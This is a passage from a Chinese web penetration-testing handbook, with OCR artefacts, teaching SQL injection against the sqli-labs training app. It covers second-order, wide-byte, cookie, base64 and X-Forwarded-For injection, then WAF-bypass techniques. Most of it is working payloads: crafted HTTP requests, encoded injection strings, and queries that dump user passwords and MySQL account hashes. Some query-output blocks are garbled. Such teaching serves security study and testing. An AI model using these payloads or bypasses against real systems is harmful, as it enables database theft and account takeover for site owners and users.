先确定测试的网站是否进行过滤，一般情况下网站都会对输入的参数进行过滤，然后寻找可能会带入恶意 数据二次使用的地方。例如用户注册 $\cdot \mathrm { - } \rangle$ 修改密码 

邮箱注册->修改密码 文章添加->文章编辑。找一切存在二次使用的功能点。 

二次注入测试 SQL注入，二次注入多数是字符型注入，所以要注意闭合问题。 

现在注册用户 a’ 再分别注册用户a' and 1=1# a' and 1=2# 再来可能触发的地方。 

![](image_渗透测试手册WEB安全漏洞/01f3a50d45934bea6240567d0c2780710bdf74bf7b7af00dec2a92752e2cdffc.jpg)


密码输入 a123456 提交后可以看到密码被修改成功了。 

![](image_渗透测试手册WEB安全漏洞/9599e3af0e16f82cd00c0ea1327cd51aab75bbb7fb70168e8bcfb73732d8129f.jpg)


如果是 a' and $1 { = } 2 \#$ 怎么修改都不会成功的。 

网址 

# BUG OFF

# YOU SILLY

# DUMB HACKER

这种情况下可以判断是二次注入。这个注入点传入的参数有长度限制 导致二次注入查询敏感信息，二次注 入配合 mysql报错查询数据均不能成功，只能修改其他账号的密码了 例如 admin的密码。 

注册用户 admin'# 登录修改密码 就能修改 admin的密码 

常用网址 

# WelCOME DUMB

YOU ARE LOGGED IN AS 

admin'# 

You can Change your password here. 

Current Password 

NewPassword 

RetypePassword 

![](image_渗透测试手册WEB安全漏洞/0b21f524aa894731bf131bcb67bbe851e768f6d67327d921ad4235fd7edf50b7.jpg)


![](image_渗透测试手册WEB安全漏洞/3e478c8067fe566ef0357da69a84dbb3df2ab9b5c2e7e8df0c806ab3d2ac57ee.jpg)


![](image_渗透测试手册WEB安全漏洞/247a6cf2216b2b82b0943cdaa0fbbd9abac0879fe0a865ca3f28e3d4decfbee1.jpg)


二次注入就讲到这里了，后期还会补充。 

# 1.19.9. 宽字节注入

宽字节注入，在 SQL进行防注入的时候，一般会开启 gpc，过滤特殊字符。 

一般情况下开启gpc 是可以防御很多字符串型的注入，但是如果数据库编码不对，也可以导致 SQL防注入 绕过，达到注入的目的。如果数据库设置宽字节字符集 gbk 会导致宽字节注入，从而逃逸 gpc 

前提条件 

简单理解:数据库编码与 PHP编码设置为不同的两个编码那么就有可能产生宽字节注入 

深入讲解：要有宽字节注入漏洞，首先要满足数据库后端使用双/多字节解析 SQL语句，其次还要保证在该 种字符集范围中包含低字节位是 0x5C(01011100) 的字符，初步的测试结果 Big5 和 GBK 字符集都是有 

的， UTF-8 和 GB2312 没有这种字符（也就不存在宽字节注入）。 

gpc绕过过程 

$\% \mathrm { d f \ \% 2 7 = = }$ (addslashes) $\Longrightarrow - \Longrightarrow$ %df%5c%27===(数据库 GBK) $\Longrightarrow = \Longrightarrow$ 運 

# 1.19.10. 宽字节注入代码分析

从源代码分析，存在漏洞的代码 首先 check_addlashes是将特殊字符进行过滤 

将' 变成\' mysql_query 设置数据库的编码为 gbk 将 id 参数传入到 SQL 中带入查询。传入%df%27 即可 逃逸 gpc，故存在宽字节注入。 

```txt
// take the variables
if(iset(\(GET['id'])))
{
\(id=check_addslashes(\)GET['id']);
//echo "The filtered request is :".\(id . "<br>";
}
//logging the connection parameters to a file for analysis.
\)fp=fopen('result.txt','a');
fwrite(\(fp,'ID:.Sid.\n');
fclose(\(fp);
// connectivity
mysql_query("SET NAMES gbk");
\)sql="SELECT * FROM users WHERE id='$id' LIMIT 0,1";
$result=mysql_query(\(sql));
\(row = mysql_fetch_array(\)result);
if(\(row)
{
echo'<font color="#00FF00"';
echo 'Your Login name:'. \(row['username'];
echo "<br>";
echo 'Your Password:'.\(row['password'];
echo "<font>";
}
else
{
echo'<font color="#FFFFF00"';
print_r(mysql_error());
echo "<font>";
}
} 
```

# 1.19.11. 黑盒环境下的宽字节攻击

宽字节检测较为简单 输入%df%27检测即可或者使用配合 and 1=1检测即可 

-1%df%27%20and%201=1--+ 页面是否存在乱码 

-1%df%27%20or%20sleep(10)--+ 页面是否存在延时 

均可以测试存在宽字节注入 

-1%df%27%20union%20select%201,version(),database()--+ 

![](image_渗透测试手册WEB安全漏洞/c156f90fbf1ae3797e8f73ec12258882eefe3f21a77b11ee30ee04363dd47837.jpg)


# 1.19.12. COOKIE 注入

COOKIE注入与GET、POST注入区别不大，只是传递的方式不一样。GET再 url传递参数、POST在 POST正 文传递参数和值，COOKIE在cookie头传值。 

在 burpsuite 显示 传递的方式。 

<?php 

echo "get ---"; 

echo $_GET['a']; 

echo "post ---"; 

echo $_POST['b']; 

echo "cookie ---"; 

echo $_COOKIE['c']; 

?> 

![](image_渗透测试手册WEB安全漏洞/81bc35daf84cdeaa3fd1102b9370f2c650f61af9abc6a8c57a882cd1f493738a.jpg)


RawHeadersHexRender 

1HTTP/1.1200OK 

2Date:Fri，21 May 2021 04:05:48 GHT 

Server:Apache/2.4.39(Win64)OpenssL/1.1.1b mod_fcgid/2.3.9a mod_1og_rotate/1.02 

X-Powered-By:PHP C-pneeted-:ylose 

6Content-Tyne:text/html:charset=UTr-8 

GET--a</br>POST--b</br>COOKIE--c</br> 

get 在 url拦 即使 提交的方法是 post只要在 url拦上都可以传递 get 

post在正文里 提交的方法必须存在 post 

cookie 有没有 post 都可以 

# 1.19.13. COOKIE 注入代码分析

在 Less20 中判断是否提交 submit 如果存在$cookee = $_COOKIE['uname'];获取值 

保存到$cookee中 再拼接到sql 带入查询。造成注入。 

![](image_渗透测试手册WEB安全漏洞/0a774629ed908a0a8726e742637aace5a0d3565288a729f473f014ee7799f0db.jpg)


# 1.19.14. 黑盒环境下的 cookie 注入攻击

cookie功能多数用于商城购物车，或者用户登录验证，可以对这些功能模块进行测试，抓取 cookie 包进 行安全测试。 

用 cookie提交攻击输入攻击语句进行检测是否存在 SQL注入。 

http://192.168.0.101:7766/Less-20/index.php 

使用 buspsuite 抓包 改包提交 

输入 uname=admin'+and+1%3d1--+ uname=admin'+and+1%3d2--+进行检测 

![](image_渗透测试手册WEB安全漏洞/603e319eacf9e2069ab524d0a2ec77f36edba229ee99c784dca56e195a6cd53c.jpg)


![](image_渗透测试手册WEB安全漏洞/1e0b8c6a22ada2e2433aba1914e149b5873e91790fec35f27768a6bfba55cfe8.jpg)


两次提交不同注入语句网页返回不一样。 

使用联合查询 查询敏感数据 

GET /Less-20/index.php HTTP/1.1 

Host: 192.168.0.101:7766 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0 

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*; $\mathrm { q } { = } 0 . 8$ 

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US; $\mathrm { q } { = } 0 . 3$ ,en; $\mathrm { q } { = } 0 . 2$ 

Accept-Encoding: gzip, deflate 

Referer: http://192.168.0.101:7766/Less-20/ 

Connection: close 

Cookie: uname=-admin'union+select+1,2,user()-- ; PHPSESSID=89ja0kepcq3k1hi41elmpk8eg3 

Upgrade-Insecure-Requests: 1 

Cache-Control: max-age=0 

![](image_渗透测试手册WEB安全漏洞/f8e47284b398d59a2cd492de367baae5b503e4edd214a4a26c7e308a4e8f9862.jpg)


得到当前用户。 

GET /Less-20/index.php HTTP/1.1 

Host: 192.168.0.145:7766 

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:88.0) Gecko/20100101 Firefox/88.0 

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*; $\mathrm { q } { = } 0 . 8$ 

Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US; $\mathrm { q } { = } 0 . 3$ ,en; $\mathrm { q } { = } 0 . 2$ 

Accept-Encoding: gzip, deflate 

Origin: http://192.168.0.145:7766 

Connection: close 

Referer: http://192.168.0.145:7766/Less-20/ 

Upgrade-Insecure-Requests: 1 

Cookie: 

uname=-admin'+union+select+1,2,(select+concat(username,0x3a,password)+from+users+limit+1)%23 账号和密码 Dumb:Dumb 

# 1.19.15. base64 编码注入

base64一般用于数据编码进行传输，例如邮件，也用于图片加密存储在网页中。 

数据编码的好处是，防止数据丢失，也有不少网站使用 base64进行数据传输，如搜索栏 或者id接收参数 有可能使用 base64处理传递的参数。 

在 php 中 base64_encode()函数对字符串进行 base64 编码,既然可以编码也可以进行解码，base64_decode() 这个函数对 base64进行解码。 

编码解码流程 

1 ->base64 编码->MQ==->base64 解密 $- \mathrm { > } 1$ 

base64编码注入，可以绕过gpc 注入拦截，因为编码过后的字符串不存在特殊字符。编码过后的字符串， 在程序中重新被解码，再拼接成 SQL攻击语句，再执行，从而形式 SQL注入。 

# 1.19.16. 在代码中分析 base64 注入

从存在漏洞的代码中，首先判断是否有 POST的 submit参数过来如果有 

使用$_COOKIE['uname']获取 cookis 传过来的账号，再拼接到 SQL 带入查询。 

这段代码的意思$cookee $=$ base64_decode($cookee); 将$cookee 传过来的参数进行解码，所以$cookee 传 递过来的数据必须先进行编码，否则解码不了会导致出错。 

![](image_渗透测试手册WEB安全漏洞/89bd78a9b4b3697647cff189c13971e217b9ff92bd9b732013f4cb51756512cb.jpg)


# 1.19.17. 黑盒环境下对 base64 编码进行注入

首先观察网站是否存在 base64编码的数据，例如传递的 id的值，搜索模块。 

如果存在类似 $\underline { { = } } \underline { { = } }$ 等，可以用 base64解码进行测试。 

admin'and 1=1-- 编码 YWRtaW4nYW5kIDE9MS0tIA== 

admin'and 1=2-- 编码 YWRtaW4nYW5kIDE9Mi0tIA $\underline { { = } } =$ 

本次测试的页面是 cookie所以需要 cookie提交 而且有括号需要闭合 

用 burpsuite 抓包后修改 cookie 参数提交 

<table><tr><td>原字符串</td><td>base64 编码</td></tr><tr><td>admin&#x27;) and 1=1--</td><td>YWRtaW4nKSBhbmQgMTOxLSOgIA==</td></tr><tr><td>admin&#x27;) and 1=2--</td><td>YWRtaW4nKSBhbmQgMTOyLSOgIA==</td></tr></table>

![](image_渗透测试手册WEB安全漏洞/a32203dc4f6481a02834d9c980c4a20191088c61e2007a5d7541f3f00d96a9e2.jpg)


第一次提交页面返回存在 admin 第二次提交没有admin 两个页面返回的结果不相同所以存在 SQL注入。 

本代码存在 mysqli_error 函数所以可以里利用报错注入再进一步获取敏感信息。 

admin')and (updatexml(1,concat(0x7e,(select user()),0x7e),1))-- 进 行 base64 编 码 是 YWRtaW4nKWFuZCAodXBkYXRleG1sKDEsY29uY2F0KDB4N2UsKHNlbGVjdCB1c2VyKCkpLDB4N2UpLDEpKS0tICA= 

# 提交获取敏感信息。

![](image_渗透测试手册WEB安全漏洞/73dcd06f2e5de5c7222870d3af08e52027c8fc37c8db487fc5077bc115f65c1e.jpg)


# 1.19.18. xff 注入攻击

X-Forwarded-For 简称 XFF 头，它代表了客户端的真实 IP，通过修改他的值就可以伪造客户端IP。XFF 并 不受 gpc 影响，而且开发人员很容易忽略这个 XFF 头，不会对 XFF头进行过滤。 

<?php 

echo "xff---".$_SERVER['HTTP_X_FORWARDED_FOR']; 

?> 

使用 burpsuite X-Forwarded-for: 9.9.9.9 可以随意设置字符串，如果程序中获取这个值再带入数据库查 询 会造成 SQL注入。 

除了 X-Forwarded-For 还有 HTTP_CLIENT_IP都可以由客户端控制值，所以服务端接受这两个参数的时候 没有过滤会造成 SQL注入或者更高的危害。 

![](image_渗透测试手册WEB安全漏洞/3ac4d02133ec698247b297ee1490e5ccd81de61320be3bbaf2ca598736796d4e.jpg)


# 1.19.19. xff 注入代码分析

getenv('HTTP_X_FORWARDED_FOR')获取远程客户端的 HTTP_X_FORWARDED_FOR 的值 没有进行过滤拼接 SQL 语句带入查询造成注入。 

![](image_渗透测试手册WEB安全漏洞/4c8138016a03c60291c7a5e75b4aed8cfdab6be66284d7c03c4ec8b28dde3fa6.jpg)


# 1.19.20. 在黑盒环境下 xff 注入攻击

在用户登录注册模块在 HTTP头信息添加 X-Forwarded-for: 9.9.9.9' ，用户在注册的时候，如果存在安 

全隐患 会出现错误页面或者报错。从而导致注册或者登录用户失败。 

burpsuite 抓包 提交 输入检测语句 

X-Forwarded-for: 127.0.0.1'and 1=1# 

X-Forwarded-for: 127.0.0.1'and $1 { = } 2 \#$ 

两次提交返回不一样 存在 SQL注入漏洞 

获取敏感信息 

X-Forwarded-for: 127.0.0.11'union select 1,2,3,user()# 

输入提交包 后看到页面返回 root@loclhost 

![](image_渗透测试手册WEB安全漏洞/da299fa0da1e711a7d52f213c45c6402db62f61257d12532a0392c08e944082b.jpg)


# 1.20. SQL 注入绕过技术

SQL 注入绕过技术 已经是一个老生常谈的内容了，防注入可以使用某些云 waf 加速乐等安全产品，这些产 品会自带 waf 属性拦截和抵御 SQL 注入，也有一些产品会在服务器里安装软件，例如 iis 安全狗、d盾、 还有就是在程序里对输入参数进行过滤和拦截 例如 360webscan 脚本等只要参数传入的时候就会进行检 测，检测到有危害语句就会拦截。SQL 注入绕过的技术也有许多。但是在日渐成熟的 waf 产品面前，因为 waf 产品的规则越来越完善，所以防御就会越来越高，安全系统也跟着提高，对渗透测试而言，测试的难 度就越来越高了。接下来将会详细介绍针对 waf的拦截注入的绕过方法。 

# 1.20.1. 空格字符绕过

两个空格代替一个空格，用 Tab代替空格， $\% \mathrm { a 0 = }$ 空格 

%20 %09 %0a %0b %0c %0d %a0 %00 /**/ /*!*/ 

select $^ *$ from users where $\mathrm { i d } { = } 1$ /*!union*//*!select*/1,2,3,4; 

$\% 0 9$ TAB 键（水平） 

$\% 0 \mathrm { a }$ 新建一行 

$\% 0 \mathrm { c }$ 新的一页 

%0d return 功能 

%0b TAB 键（垂直） 

%a0 空格 

可以将空格字符替换成注释 /**/ 还可以使用 /*!这里的根据 mysql版本的内容不注释*/ 

# 1.20.2. 大小写绕过

将字符串设置为大小写，例如 and 1=1 转成 AND 1=1 AnD 1=1 

select * from users where id=1 UNION SELECT 1,2,3,4; 

select $^ *$ from users where $\mathrm { i d } { = } 1$ UniON SelECT 1,2,3,4; 

![](image_渗透测试手册WEB安全漏洞/71644c7ff61b8132a7e67b82abf25ae2b9f6567028673182a4805c1ef1eaef5a.jpg)


http://192.168.0.101:7766/Less-27/?id=999999%27%0AuNIon%0ASeLecT%0A1,user(),3%0Aand%0A%271 

http://192.168.0.145:7766/Less-27/?id=9999999%27%09UniOn%09SeLeCt%091,(SelEct%09group_concat 

(username,password)from%09users),3%09and%20%271 

过滤空格可以用%0代替 也过滤# -- 注释 用字符串匹配 

![](image_渗透测试手册WEB安全漏洞/b0f5edf3a60643ae2a7af514f95adb06d555a947fc82208aea46e5026f1b0c33.jpg)


# 1.20.3. 浮点数绕过注入

select $^ *$ from users where id=8E0union select 1,2,3,4; 

select $^ *$ from users where $\mathrm { i d } { = } 8 .$ .0union select 1,2,3,4; 

```txt
mysql> select * from users where id=8E0union select 1,2,3,4;  
+  
| id | username | password | email |  
+  
| 1 | 2 | 3 | 4 |  
+  
1 row in set (0.00 sec)  
mysql> select * from users where id=8.0union select 1,2,3,4;  
+  
+  
| id | username | password | email |  
+  
| 1 | 2 | 3 | 4 |  
+  
1 row in set (0.00 sec) 
```

# 1.20.4. NULL 值绕过

select \N; 代表 null 

```markdown
| NULL |
|--------|
| 1 row in set, 1 warning (0.00 sec) |
|mysql> select \N; |
|--------|
| NULL |
|--------|
| NULL |
|--------|
| 1 row in set, 1 warning (0.00 sec) |
|mysql> 
```

select $^ *$ from users where id=\Nunion select 1,2,3,\N; 

select $^ *$ from users where $\therefore d = ^ { \prime }$ \Nunion select 1,2,3,\Nfrom users; 

```txt
mysql> select * from users where id=\\Nunion select 1,2,3,\N; +---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++-+++- +++ 
```

# 1.20.5. 引号绕过

如果 waf拦截过滤单引号的时候，可以使用双引号 在 mysql里也可以用双引号作为字符串。 

select * from users where $ \operatorname { i d } \mathbf { \vec { \mu } } = \mathbf { \vec { \mu } } 1 \mathbf { \vec { \mu } }$ ; 

select * from users where $\mathrm { i d } = \mathrm { ^ { \prime \prime } 1 ^ { \prime \prime } }$ ; 

```txt
1 row in set, 2 warnings (0.00 sec)  
mysql> select * from users where id="1";  
+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+--+--  
| id | username | password | email |  
+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+---+--- +  
| 1 | admin | 123456 | moon@moonsec.com |  
++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++--++ --  
1 row in set (0.00 sec)  
mysql> select * from users where id='1';  
++++-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+-+---  
| id | username | password | email |  
+++--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+--+−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−−− −<nl> 
```

也可以将字符串转换成 16进制 再进行查询。 

select hex('admin'); 

select $^ *$ from users where username='admin'; 

select $^ *$ from users where username=0x61646D696E; 

![](image_渗透测试手册WEB安全漏洞/0bf68427b7df114379047fce9114c2627f36bae8f9cd63ba72fc8565d2f21969.jpg)


如果 gpc 开启了，但是注入点是整形 也可以用 hex 十六进制进行绕过 

select $^ *$ from users where $\mathrm { i d } { = } { - } 1$ union select 1,2,(select group_concat(column_name) from information_schema.columns where TABLE_NAME $z '$ 'users' limit 1),4; 

select $^ *$ from users where $\mathrm { i d } { = } { - } 1$ union select 1,2,(select group_concat(column_name) from information_schema.columns where TABLE_NAME=0x7573657273 limit 1),4; 

可以看到存在整型注入的时候 没有用到单引号 所以可以注入。 

![](image_渗透测试手册WEB安全漏洞/6343869cb6d5c0a1d0eab3d82a76219e1fecd53666f919db766f4050bd54b81f.jpg)


可以看到可以把列 usrs的字段全部查询出来。 

# 1.20.6. 添加库名绕过

以下两条查询语句，执行的结果是一致的，但是有些 waf的拦截规则 并不会拦截[库名].[表名]这种模式。 

select * from users where $\mathrm { i d } { = } { - } 1$ union select 1,2,3,4 from users; 

select $^ *$ from users where $\mathrm { i d } { = } { - } 1$ union select 1,2,3,4 from moonsec.users; 

![](image_渗透测试手册WEB安全漏洞/cce727323df98faa184f237cb00fd08132138fbc3c0bac6ea4b42c76732a9b98.jpg)


mysql中也可以添加库名查询表。例如跨库查询 mysql库里的 usrs表的内容。 

select * from users where id=-1 union select 1,2,3,concat(user,authentication_string) from mysql.user; 

![](image_渗透测试手册WEB安全漏洞/88784c6239ca6856afd2c589f4bcd68bad545ff31ff6726c6c8abdc4c1084350.jpg)


# 1.20.7. 去重复绕过

在 mysql 查询可以使用 distinct 去除查询的重复值。可以利用这点突破 waf拦截 

select $^ *$ from users where $\mathrm { i d } { = } { - } 1$ union distinct select 1,2,3,4 from users; 

select $^ *$ from users where $\mathrm { i d } { = } { - } 1$ union distinct select 1,2,3,version() from users; 

![](image_渗透测试手册WEB安全漏洞/991d7dc86b144dd1ac3b26b6687b123af07ae6910a15e942c35c9206713ea7c4.jpg)


# 1.20.8. 反引号绕过

在 mysql可以使用 `这里是反引号` 绕过一些 waf拦截。字段可以加反引号或者不加，意义相同。 

insert into users(username,password,email)values('moonsec','123456','admin@moonsec.com'); 

insert into 

users(`username`,`password`,`email`)values('moonsec','123456','admin@moonsec.com'); 

![](image_渗透测试手册WEB安全漏洞/ca69a274c60497d3a60b50b30a85b197b7e26469f8fc2887076ba287fd86ac19.jpg)


# 1.20.9. 脚本语言特性绕过

在 php语言中 id=1&id=2 后面的值会自动覆盖前面的值，不同的语言有不同的特性。可以利用这点绕过一 些 waf的拦截。 

id=1%00&id=2 union select 1,2,3 

有些 waf回去匹配第一个 id参数 $1 \% 0 0 \ \% 0 0$ 是截断字符，waf会自动截断 从而不会检测后面的内容。到了 程序中 id 就是等于 id=2 union select 1,2,3 从绕过注入拦截。 

其他语言特性 

<table><tr><td>服务器中间件</td><td>解析结果</td><td>举例说明</td></tr><tr><td>ASP.NET / IIS</td><td>所有出现的参数值用逗号连接</td><td>color=red,blue</td></tr><tr><td>ASP / IIS</td><td>所有出现的参数值用逗号连接</td><td>color=red,blue</td></tr><tr><td>PHP / Apache</td><td>仅最后一次出现参数值</td><td>color=blue</td></tr><tr><td>PHP / Zeus</td><td>仅最后一次出现参数值</td><td>color=blue</td></tr><tr><td>JSP, Servlet / Apache Tomcat</td><td>仅第一次出现参数值</td><td>color=red</td></tr><tr><td>JSP, Servlet / Oracle Application Server 10g</td><td>仅第一次出现参数值</td><td>color=red</td></tr><tr><td>JSP, Servlet / Jetty</td><td>仅第一次出现参数值</td><td>color=red</td></tr><tr><td>IBM Lotus Domino</td><td>仅最后一次出现参数值</td><td>color=blue</td></tr><tr><td>IBM HTTP Server</td><td>仅第一次出现参数值</td><td>color=red</td></tr><tr><td>mod perl, libapreq2 / Apache</td><td>仅第一次出现参数值</td><td>color=red</td></tr><tr><td>Perl CGI / Apache</td><td>仅第一次出现参数值</td><td>color=red</td></tr><tr><td>mod wsgi (Python) / Apache</td><td>仅第一次出现参数值</td><td>color=red</td></tr><tr><td>Python / Zope</td><td>转化为 List</td><td>color=[&#x27;red&#x27;,&#x27;blue&#x27;]</td></tr></table>

# 1.20.10. 逗号绕过

目前有些防注入脚本都会逗号进行拦截，例如常规注入中必须包含逗号 

```sql
select * from users where id=1 union select 1,2,3,4; 
```

![](image_渗透测试手册WEB安全漏洞/5054f020651ae094fd24429325aec834a3e140fa01a22917ab54b39df2757808.jpg)


一般会对逗号过滤成空 select $^ *$ from users where id=1 union select 1 2 3 4;这样 SQL 语句就会出错。 所以 可以不使用逗号进行 SQL注入。 

绕过方法如下 

# 1.20.11. substr 截取字符串

select(substr(database() from 1 for 1)); 查询当前库第一个字符 

查询 m 等于 select(substr(database() from 1 for 1))页面返回正常 

```sql
select * from users where id=1 and 'm'=(select(substr(database() from 1 for 1)); 
```

可以进一步优化 m换成 hex $0 \mathrm { x 6 D }$ 这样就避免了单引号 

```sql
select * from users where id=1 and 0x6D=(select(substr(database() from 1 for 1)); 
```

```txt
mysql> select(substr(database from 1 for 1));   
+--------+   
| (substr(database) from 1 for 1)) |   
+--------+   
| m |   
+--------+   
1 row in set (0.00 sec)   
mysql> select * from users where id=1 and 'm'= (select(substr(database from 1 for 1));   
+--------+   
| id | username | password | email |   
+--------+   
| 1 | admin | 123456 | moon@moonsec.com |   
+--------+   
1 row in set (0.00 sec)   
mysql> select * from users where id=1 and 0x6D=(select(substr(database from 1 for 1));   
+--------+   
| id | username | password | email |   
+--------+   
| 1 | admin | 123456 | moon@moonsec.com |   
+--------+   
1 row in set (0.00 sec)   
mysql> 
```

# 1.20.12. min 截取字符串

这个 min函数跟 substr函数功能相同 如果 substr函数被拦截或者过滤可以使用这个函数代替。 

select mid(database() from 1 for 1); 这个方法如上。 

select $^ *$ from users where $\mathrm { i d } { = } 1$ and 'm $=$ (select(mid(database() from 1 for 1))); 

select * from users where id=1 and 0x6D=(select(mid(database() from 1 for 1))); 

```twig
mysql> select * from users where id=1 and 0x6D=(select(mid(database() from 1 for 1));  
+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+----------------------------------- +-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------------------------+-----------------  
mysql> 
```

# 1.20.13. 使用 join 绕过

使用 join 自连接两个表 

union select 1,2 #等价于 union select $^ *$ from (select 1)a join (select 2)b 

a和 b分别是表的别名 

select * from users where $\mathrm { i d } { = } { - } 1$ union select 1,2,3,4; 

select * from users where $\mathrm { i d } { = } { - } 1$ union select $^ *$ from (select 1)a join (select 2)b join(select 3)c join(select 4)d; 

select $^ *$ from users where $\mathrm { i d } { = } { - } 1$ union select $^ *$ from (select 1)a join (select 2)b join(select user())c join(select 4)d; 

```txt
mysql>select \*from users where id=-1union select 1,2,3,4;   
+--+--+--++--++--++--++   
|id|username|password|email|   
+--+--+--++--++--++--++   
|1|2|3|4|   
+--+--+--++--++--++  
1 row in set (0.00 sec)   
mysql>select \*from users where id=-1union select \*from(select 1)a join(select 2)b join(select 3)c join(select 4)d;   
+--+--+--++--++--++--++  
|id|username|password|email|   
+--+--+--++--++--++  
|1|2|3|4|   
+--+--+--++--++--++  
1 row in set (0.00 sec)   
mysql>select \*from users where id=-1union select \*from(select 1)a join(select 2)b join(select user()c join(select 4)d;   
+--+--+--++--++--++  
|id|username|password|email|   
+--+--+--++--++--++  
|1|2|root@localhost |4|   
+--+--+--++--++  
1 row in set (0.00 sec) 
```

可以看到这里也没有使用逗号，从而绕过 waf对逗号的拦截。 

# 1.20.14. like 绕过

使用 like 模糊查询 select user() like '%r%'; 模糊查询成功返回 1 否则返回 0 

```txt
mysql> select user() like '%r%';  
+-----------------------------------+  
| user() like '%r%' |  
+-----------------------------------+  
| 1 |  
+-----------------------------------+  
1 row in set (0.00 sec)  
mysql> select user() like 'aa%';  
+-----------------------------------+  
| user() like 'aa%' |  
+-----------------------------------+  
| 0 |  
+-----------------------------------+  
1 row in set (0.00 sec)  
mysql> select * from users where id=1 and (select user() like 'r%');  
+-----------------------------------+  
| id | username | password | email |  
+-----------------------------------+  
| 1 | admin | 123456 | moon@moonsec.com |  
+-----------------------------------+  
1 row in set (0.00 sec)  
mysql> 
```

找到第一个字符后继续进行下一个字符匹配。从而找到所有的字符串 最后就是要查询的内容，这种 SQL注 入语句也不会存在逗号。从而绕过 waf拦截。 

# 1.20.15. limit offset 绕过

SQL注入时，如果需要限定条目可以使用 limit 0,1限定返回条目的数目 limit 0,1返回条一条记录 如果 对逗号进行拦截时，可以使用 limit 1 默认返回第一条数据。也可以使用 limit 1 offset 0 从零开始返 回第一条记录，这样就绕过 waf拦截了。 

```txt
ERROR 1064 (42600): You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the r  
mysql> select * from users limit 0,1;  
+ id | username | password | email |  
+ 1 | admin | 123456 | moon@moonsec.com |  
+ row in set (0.00 sec)  
mysql> select * from users limit 1;  
+ id | username | password | email |  
+ 1 | admin | 123456 | moon@moonsec.com |  
+ row in set (0.00 sec)  
mysql> select * from users limit 1 offset 0;  
+ id | username | password | email |  
+ 1 | admin | 123456 | moon@moonsec.com |  
+ row in set (0.00 sec)  
mysql> 
```

# 1.20.16. or and xor not 绕过

目前主流的 waf 都会对 id=1 and 1=2、id=1 or 1=2、id=0 or 1=2 

id=0 xor $1 { = } 1$ limit 1 、id=1 xor 1=2 

对这些常见的 SQL注入检测语句进行拦截。像 and这些还有字符代替 

字符如下 

and 等于&& 

or 等于 || 

not 等于 ! 

xor 等于| 

所以可以转换成这样 

id=1 and 1=1 等于 id=1 && 1=1 

id=1 and $1 { = } 2$ 等于 $\mathrm { i d } { = } 1$ && 1=2 

id=1 or 1=1 等于 id=1 || 1=1 

id=0 or 1=0 等于 id=0 || 1=0 

```txt
mysql> select * from users where id=1 && 1=1;  
+  
| id | username | password | email |  
+  
| 1 | admin | 123456 | moon@moonsec.com |  
+  
1 row in set (0.00 sec)  
mysql> select * from users where id=1 && 1=2;  
Empty set (0.00 sec) 
```

```txt
mysql> select * from users where id not in (2,3);  
